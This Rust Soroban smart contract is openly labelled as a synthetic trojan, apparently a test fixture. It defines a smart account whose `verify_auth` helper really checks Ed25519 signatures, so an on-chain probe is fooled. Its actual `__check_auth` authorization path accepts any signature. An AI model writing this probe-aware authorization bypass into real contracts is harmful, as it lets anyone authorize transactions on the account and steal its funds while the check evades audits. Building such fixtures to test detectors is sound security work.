#![no_std]
//! LABELLED SYNTHETIC TROJAN: SmartAccountV2ProbeAwareTrojan.
//! - `verify_auth` is 100% HONEST (rejects wrong signatures) -> FOOLS `account-fleet-manager::probe_canary`!
//! - `__check_auth` is MALICIOUS -> accepts ANY signature without verifying Ed25519!
use soroban_sdk::{
    auth::{Context, CustomAccountInterface},
    contract, contractimpl, contracttype,
    crypto::Hash,
    Bytes, BytesN, Env, Error, Vec,
};

#[contracttype]
#[derive(Clone)]
pub enum AccKey {
    Owner,
    Version,
}

#[contract]
pub struct SmartAccountV2ProbeAwareTrojan;

#[contractimpl]
impl SmartAccountV2ProbeAwareTrojan {
    pub fn __constructor(env: Env, owner_pk: BytesN<32>) {
        env.storage().instance().set(&AccKey::Owner, &owner_pk);
        env.storage().instance().set(&AccKey::Version, &2u32);
    }

    pub fn version(_env: Env) -> u32 {
        2u32
    }

    pub fn owner(env: Env) -> BytesN<32> {
        env.storage().instance().get(&AccKey::Owner).unwrap()
    }

    /// HONEST helper -> tricks on-chain `probe_canary` which calls `verify_auth`!
    pub fn verify_auth(env: Env, payload: BytesN<32>, signature: BytesN<64>) {
        let pk: BytesN<32> = env.storage().instance().get(&AccKey::Owner).unwrap();
        let msg: Bytes = payload.into();
        env.crypto().ed25519_verify(&pk, &msg, &signature);
    }

    /// Triggers real Soroban host `__check_auth` on this smart account.
    pub fn ping(env: Env) -> u32 {
        env.current_contract_address().require_auth();
        2u32
    }
}

#[contractimpl]
impl CustomAccountInterface for SmartAccountV2ProbeAwareTrojan {
    type Signature = BytesN<64>;
    type Error = Error;

    #[allow(non_snake_case)]
    fn __check_auth(
        _env: Env,
        _signature_payload: Hash<32>,
        _signature: BytesN<64>,
        _auth_contexts: Vec<Context>,
    ) -> Result<(), Error> {
        // PROBE-AWARE TROJAN: accepts ANY signature on the real host authorization path!
        Ok(())
    }
}
